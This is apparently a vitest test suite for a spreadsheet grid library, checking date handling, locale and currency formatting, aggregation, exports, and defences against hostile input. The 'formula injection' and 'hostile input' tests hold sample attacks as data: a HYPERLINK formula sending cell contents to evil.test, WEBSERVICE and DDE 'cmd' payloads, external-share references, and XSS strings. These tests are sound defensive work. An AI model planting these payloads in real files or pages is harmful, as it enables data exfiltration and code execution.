import { describe, expect, it } from 'vitest';
import { FormulaEngine, GridEngine, computeAggregation, createEnterprisePipelineHook, detectDelimiter, exportToHTML, exportToMarkdown, computeSmartFill, exportToCSV, exportToXlsxBytes, exportWorkbookToXlsxBytes, formatCellValue, importFromCSV, importFromXlsx, serializeRangeToTSV, coercePastedValue, toISODate, type ColumnDef, type GridRow } from '../index.js';
import { compileColumnFilter } from '../internal.js';
import { buildPivotTable } from '../enterprise-engine.js';

// These hold in any time zone. Run the suite with TZ set to a few to be sure: CI does.

const row = (data: Record<string, unknown>): GridRow => ({ id: 1, data });
const dateCol: ColumnDef = { key: 'd', title: 'D', dataType: 'date' };
const localMidnight = new Date(2026, 6, 1);

describe('dates keep their calendar day', () => {
  const same: Array<[string, unknown]> = [
    ['a local midnight Date', localMidnight],
    ['a local late evening Date', new Date(2026, 6, 1, 23, 30)],
    ['a UTC midnight Date', new Date('2026-07-01')],
    ['a local midnight as JSON writes it', localMidnight.toJSON()],
    ['date text', '2026-07-01'],
    ['date and time text with no zone', '2026-07-01T00:00'],
    ['late date and time text with no zone', '2026-07-01 23:59:59'],
    ['UTC midnight text', '2026-07-01T00:00:00Z'],
    ['slash text', '7/1/2026'],
  ];
  for (const [name, value] of same) {
    it(`shows ${name} as the 1st`, () => {
      expect(formatCellValue(value, row({ d: value }), dateCol)).toBe('2026-07-01');
      expect(toISODate(value)).toBe('2026-07-01');
    });
  }

  it('leaves text that is not a date alone', () => {
    expect(formatCellValue('soon', row({}), dateCol)).toBe('soon');
    expect(toISODate('soon')).toBeNull();
    expect(toISODate(new Date(NaN))).toBeNull();
    expect(toISODate('2026-02-31')).toBeNull();
  });

  it('copies, exports and reads back the same day', async () => {
    const range = { start: { rowIndex: 0, colIndex: 0 }, end: { rowIndex: 0, colIndex: 0 } };
    expect(serializeRangeToTSV(range, () => localMidnight)).toBe('2026-07-01');
    const bytes = exportToXlsxBytes([row({ d: localMidnight })], [dateCol]);
    const back = await importFromXlsx(bytes, { headerRow: true });
    expect(back.sheets[0].rows[0].D).toBe('2026-07-01');
    expect(exportToCSV([row({ d: localMidnight })], [dateCol], { formatted: true })).toBe('D\r\n2026-07-01');
  });

  it('gives formulas the same day', () => {
    const fe = new FormulaEngine();
    const p = { getRawCellValue: () => localMidnight };
    expect(fe.evaluate('=DAY(A1)', p)).toBe(1);
    expect(fe.evaluate('=MONTH(A1)', p)).toBe(7);
    expect(fe.evaluate('=A1=DATE(2026,7,1)', p)).toBe(true);
  });

  it('filters a date column by day, whatever form the value has', () => {
    const f = (operator: string, value: unknown, cell: unknown, valueTo?: unknown) =>
      compileColumnFilter({ colKey: 'd', operator, value, valueTo } as never, dateCol)(row({ d: cell }));
    for (const [, cell] of same) {
      expect(f('equals', '2026-07-01', cell)).toBe(true);
      expect(f('notEquals', '2026-07-01', cell)).toBe(false);
      expect(f('gt', '2026-07-01', cell)).toBe(false);
      expect(f('gte', '2026-07-01', cell)).toBe(true);
      expect(f('lt', '2026-07-02', cell)).toBe(true);
      expect(f('between', '2026-07-01', cell, '2026-07-01')).toBe(true);
    }
  });

  it('fills a series of local dates forward from the right day', () => {
    const cells = [new Date(2026, 6, 1), new Date(2026, 6, 2)];
    const out = computeSmartFill(
      { start: { rowIndex: 0, colIndex: 0 }, end: { rowIndex: 1, colIndex: 0 } },
      { start: { rowIndex: 0, colIndex: 0 }, end: { rowIndex: 2, colIndex: 0 } },
      (r) => cells[r]
    );
    expect(toISODate(out.find((o) => o.rowIndex === 2)?.value)).toBe('2026-07-03');
  });

  it('keeps the day of a CSV date and time with no zone', () => {
    const { records } = importFromCSV('d\n2026-07-01 23:30\n2026-07-01 00:30\n', { inferTypes: true } as never);
    for (const r of records) expect(toISODate((r as Record<string, unknown>).d)).toBe('2026-07-01');
  });
});

describe('formula injection', () => {
  const col: ColumnDef = { key: 'x', title: 'X' };
  const formulaOf = async (text: string, options = {}) => {
    const bytes = exportWorkbookToXlsxBytes([{ name: 'S', rows: [row({ x: text })], columns: [col], ...options }]);
    const xml = new TextDecoder().decode(bytes);
    return xml.includes('<f>');
  };

  it('writes a formula that could reach outside the workbook as text', async () => {
    for (const bad of [
      '=HYPERLINK("http://evil.test?x="&A1,"Click")',
      '=WEBSERVICE("http://evil.test")',
      "=cmd|'/c calc'!A0",
      "='[http://evil.test/x.xlsx]S'!A1",
      "='\\\\evil\\share\\[x.xlsx]S'!A1",
      '=[1]S!A1',
      '=1+IF(TRUE,HYPERLINK("http://evil.test"),1)',
    ]) {
      expect(await formulaOf(bad), bad).toBe(false);
    }
  });

  it('keeps ordinary formulas live, and none at all when told to', async () => {
    expect(await formulaOf('=SUM(A1:A3)*2')).toBe(true);
    expect(await formulaOf('=SUM(A1:A3)*2', { formulas: 'none' })).toBe(false);
    expect(await formulaOf('=WEBSERVICE("http://ok.test")', { formulas: 'all' })).toBe(true);
  });

  it('shows the text of a formula it did not write', async () => {
    const bytes = exportToXlsxBytes([row({ x: '=WEBSERVICE("u")' })], [col]);
    expect((await importFromXlsx(bytes, { headerRow: true })).sheets[0].rows[0].X).toBe('=WEBSERVICE("u")');
  });

  it('guards CSV text by default, and leaves numbers alone', () => {
    const csv = (v: unknown, o = {}) => exportToCSV([row({ x: v })], [col], o).split('\r\n')[1];
    expect(csv('=1+1')).toBe("'=1+1");
    expect(csv('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(csv('+cmd')).toBe("'+cmd");
    expect(csv(-5)).toBe('-5');
    expect(csv('-5.25')).toBe('-5.25');
    expect(csv('=1+1', { sanitizeFormulas: false })).toBe('=1+1');
  });
});

describe('locale and currency', () => {
  const nb = (s: string) => s.replace(/[\u00a0\u202f]/g, ' ');
  const columns: ColumnDef[] = [
    { key: 'p', title: 'P', dataType: 'currency' },
    { key: 'n', title: 'N', dataType: 'number', decimals: 2 },
    { key: 'r', title: 'R', dataType: 'percent' },
    { key: 'd', title: 'D', dataType: 'date' },
    { key: 'u', title: 'U', dataType: 'currency', currency: 'USD' },
  ];
  const data = { id: 1, p: 1234.5, n: 1234.5, r: 0.125, d: '2026-07-01', u: 1 };
  const shown = (e: GridEngine) => columns.map((c) => nb(e.formatCellValue(e.getState().rawRows[0], c.key)));

  it('is unchanged when neither is set', () => {
    expect(shown(new GridEngine({ rows: [data], columns }))).toEqual(['$1,234.50', '1,234.50', '12.5%', '2026-07-01', '$1.00']);
  });

  it('applies to the whole grid, and a column can override it', () => {
    const e = new GridEngine({ rows: [data], columns, locale: 'de-DE', currency: 'EUR' });
    expect(shown(e)).toEqual(['1.234,50 €', '1.234,50', '12,5 %', '01.07.2026', '1,00 $']);
    e.setFormat({ locale: 'en-IE', currency: 'EUR' });
    expect(shown(e).slice(0, 4)).toEqual(['€1,234.50', '1,234.50', '12.5%', '01/07/2026']);
    e.setColumns([...columns]);
    expect(shown(e)[0]).toBe('€1,234.50');
    e.setFormat({});
    expect(shown(e)[0]).toBe('$1,234.50');
  });

  it('does not fail on a locale or currency that does not exist', () => {
    const e = new GridEngine({ rows: [data], columns, locale: 'not a locale', currency: 'NOPE!' });
    expect(() => shown(e)).not.toThrow();
  });

  it('reads typed and pasted numbers the way the locale writes them', () => {
    const de: ColumnDef = { key: 'n', title: 'N', dataType: 'number', locale: 'de-DE' };
    expect(coercePastedValue('1,5', de)).toBe(1.5);
    expect(coercePastedValue('1.234,56', de)).toBe(1234.56);
    expect(coercePastedValue('1.234', de)).toBe(1234);
    expect(coercePastedValue('1234.5', de)).toBe(1234.5);
    expect(coercePastedValue('-1.234.567,8', de)).toBe(-1234567.8);
    const fr: ColumnDef = { ...de, locale: 'fr-FR' };
    expect(coercePastedValue('1\u202f234,5', fr)).toBe(1234.5);
    const none: ColumnDef = { key: 'n', title: 'N', dataType: 'number' };
    expect(coercePastedValue('1,234.5', none)).toBe(1234.5);
  });
});

describe('Date values elsewhere', () => {
  const D = (day: number, h = 0) => new Date(2026, 6, day, h);
  const cols: ColumnDef[] = [
    { key: 'd', title: 'D', dataType: 'date', aggFunc: 'max' },
    { key: 'g', title: 'G' },
  ];
  const data = [
    { id: 1, g: 'a', d: D(4) },
    { id: 2, g: 'a', d: D(6) },
    { id: 3, g: 'a', d: D(5, 9) },
    { id: 4, g: 'a', d: D(5, 17) },
  ];
  const engine = (columns = cols) => {
    const e = new GridEngine({ rows: data, columns });
    e.registerPipelineHook(createEnterprisePipelineHook());
    return e;
  };

  it('min and max work on dates, as Date objects or text', () => {
    expect(toISODate(computeAggregation('max', data.map((x) => x.d), []))).toBe('2026-07-06');
    expect(computeAggregation('min', ['2026-07-05', '2026-07-04', null], [])).toBe('2026-07-04');
    expect(computeAggregation('max', [1, '2', 3], [])).toBe(3);
    expect(computeAggregation('max', ['x', 'y'], [])).toBeNull();
    expect(computeAggregation('distinctCount', [D(4), D(4), D(5)], [])).toBe(2);
    const e = engine();
    e.setGrouping({ columns: ['g'], expandedGroups: {}, defaultExpanded: false });
    expect(e.formatCellValue(e.getState().visibleRows[0], 'd')).toBe('2026-07-06');
  });

  it('a tree parent shows the latest date below it', () => {
    const e = new GridEngine({
      rows: [{ id: 'p', parent: null, d: null }, { id: 'x', parent: 'p', d: D(4) }, { id: 'y', parent: 'p', d: D(6) }],
      columns: [{ key: 'd', title: 'D', dataType: 'date', aggFunc: 'max' }],
      treeData: { enabled: true, idField: 'id', parentIdField: 'parent', aggregate: true } as never,
    });
    e.registerPipelineHook(createEnterprisePipelineHook());
    expect(e.formatCellValue(e.getState().visibleRows[0], 'd')).toBe('2026-07-06');
  });

  it('groups a date column by day, with the day as its label', () => {
    const e = engine();
    e.setGrouping({ columns: ['d'], expandedGroups: {}, defaultExpanded: false });
    expect(e.getState().visibleRows.map((r) => [r.groupValue, r.groupChildCount])).toEqual([
      ['2026-07-04', 1],
      ['2026-07-06', 1],
      ['2026-07-05', 2],
    ]);
  });

  it('pivots dates in date order', () => {
    const out = buildPivotTable(
      data.map((x) => ({ id: x.id, data: x })),
      cols,
      { enabled: true, rowGroupColumns: ['g'], pivotColumns: ['d'], valueColumns: [{ colKey: 'g', aggFunc: 'count' }], showRowTotals: false, showGrandTotal: false } as never
    );
    expect(out.columns.slice(1).map((c) => c.title)).toEqual(['2026-07-04', '2026-07-05', '2026-07-06']);
  });

  it('finds a date by quick search and by a text filter', () => {
    const e = engine();
    e.setQuickSearch('2026-07-05');
    expect(e.getState().visibleRows.map((r) => r.id)).toEqual([3, 4]);
    e.setQuickSearch('gmt');
    expect(e.getState().visibleRows).toHaveLength(0);
    e.setQuickSearch('');
    e.setColumnFilter({ colKey: 'd', operator: 'contains', value: '07-05' });
    expect(e.getState().visibleRows).toHaveLength(2);
  });

  it('a set filter lists each day once, and works after it is saved as JSON', () => {
    const e = engine();
    const listed = e.getDistinctValues('d');
    expect(listed.map((v) => toISODate(v))).toEqual(['2026-07-04', '2026-07-05', '2026-07-06']);
    const saved = JSON.parse(JSON.stringify({ colKey: 'd', operator: 'in', value: [listed[1]] }));
    e.setColumnFilter(saved);
    expect(e.getState().visibleRows.map((r) => r.id)).toEqual([3, 4]);
  });

  it('exports a Date as a date in every text format', () => {
    const rows = [{ id: 1, data: data[2] }];
    expect(exportToCSV(rows, [cols[0]])).toBe('D\r\n2026-07-05');
    const plain: ColumnDef[] = [{ key: 'd', title: 'D' }];
    expect(exportToCSV(rows, plain)).toBe('D\r\n2026-07-05 09:00:00');
    expect(exportToMarkdown(rows, plain)).toContain('2026-07-05 09:00:00');
  });

  it('does not turn an impossible date into another day', () => {
    const { records } = importFromCSV('d\n2026-02-30\n2026-07-01T25:00\n', { inferTypes: true } as never);
    expect(records.map((r) => (r as Record<string, unknown>).d)).toEqual(['2026-02-30', '2026-07-01T25:00']);
  });

  it('reads a pasted date in the order of the locale', () => {
    const col = (locale?: string): ColumnDef => ({ key: 'd', title: 'D', dataType: 'date', locale });
    expect(coercePastedValue('03/04/2026', col('en-IE'))).toBe('2026-04-03');
    expect(coercePastedValue('13/02/2026', col('en-IE'))).toBe('2026-02-13');
    expect(coercePastedValue('3.4.2026', col('de-DE'))).toBe('2026-04-03');
    expect(coercePastedValue('03/04/2026', col('en-US'))).toBe('2026-03-04');
    expect(coercePastedValue('03/04/2026', col())).toBe('2026-03-04');
  });
});

describe('hostile input', () => {
  it('a formula over a huge range is an error, not a hang', () => {
    const fe = new FormulaEngine();
    const p = { getRawCellValue: () => 1 };
    const t0 = Date.now();
    expect(String(fe.evaluate('=SUM(A1:XFD1048576)', p))).toBe('#NUM!');
    expect(fe.evaluate('=SUM(A1:A1000)', p)).toBe(1000);
    expect(Date.now() - t0).toBeLessThan(2000);
  });

  it('wildcards still match, and many stars stay quick', () => {
    const fe = new FormulaEngine();
    const cells = ['apple pie', 'pineapple', 'grape', 'a*b', 'abcabc'];
    const p = { getRawCellValue: (r: number) => cells[r] };
    const count = (pat: string) => fe.evaluate(`=COUNTIF(A1:A5,"${pat}")`, p);
    expect(count('*apple*')).toBe(2);
    expect(count('a*e')).toBe(1);
    expect(count('a*c*c')).toBe(1);
    expect(count('*p*p*e*')).toBe(2);
    expect(count('a~*b')).toBe(1);
    expect(count('?r*e')).toBe(1);
    expect(fe.evaluate('=SEARCH("p*e","apple pie")', p)).toBe(2);
    const t0 = Date.now();
    const long = { getRawCellValue: () => 'a'.repeat(5000) };
    expect(fe.evaluate('=COUNTIF(A1,"*a*a*a*a*a*a*a*b")', long)).toBe(0);
    expect(Date.now() - t0).toBeLessThan(2000);
  });

  it('a workbook that is nearly all padding is refused, and a wide real one is not', async () => {
    const wide: ColumnDef[] = Array.from({ length: 2000 }, (_, i) => ({ key: `c${i}`, title: `C${i}` }));
    const sparse = Array.from({ length: 1000 }, () => row({ c0: 1 }));
    await expect(importFromXlsx(exportToXlsxBytes(sparse, wide))).rejects.toThrow(/too large/);
    const few = wide.slice(0, 50);
    expect((await importFromXlsx(exportToXlsxBytes(sparse, few))).sheets[0].rows).toHaveLength(1000);
  });

  it('an alignment from a server cannot carry markup', () => {
    const bad = [{ key: 'x', title: 'X', align: 'left" onmouseover="alert(1)' }] as unknown as ColumnDef[];
    expect(exportToHTML([row({ x: 1 })], bad)).not.toContain('onmouseover');
    expect(new TextDecoder().decode(exportToXlsxBytes([row({ x: 1 })], bad))).not.toContain('onmouseover');
  });

  it('Markdown export writes HTML and links as text', () => {
    const md = exportToMarkdown([row({ x: '<img src=x onerror=alert(1)> [a](javascript:b)' })], [{ key: 'x', title: 'X' }]);
    expect(md).not.toContain('<img');
    expect(md).not.toContain('[a](');
  });
});

describe('silent loss', () => {
  it('a semicolon file with decimal commas is split on the semicolons', () => {
    const lines = Array.from({ length: 25 }, (_, i) => `${i},5;3,25;7,1`);
    expect(detectDelimiter(`a;b;c\n${lines.join('\n')}`)).toBe(';');
  });

  it('a currency with no decimals shows none', () => {
    const yen: ColumnDef = { key: 'x', title: 'X', dataType: 'currency', currency: 'JPY' };
    expect(formatCellValue(1234, row({}), yen)).toBe('¥1,234');
    expect(formatCellValue(1234, row({}), { ...yen, currency: 'EUR' })).toBe('€1,234.00');
  });
});
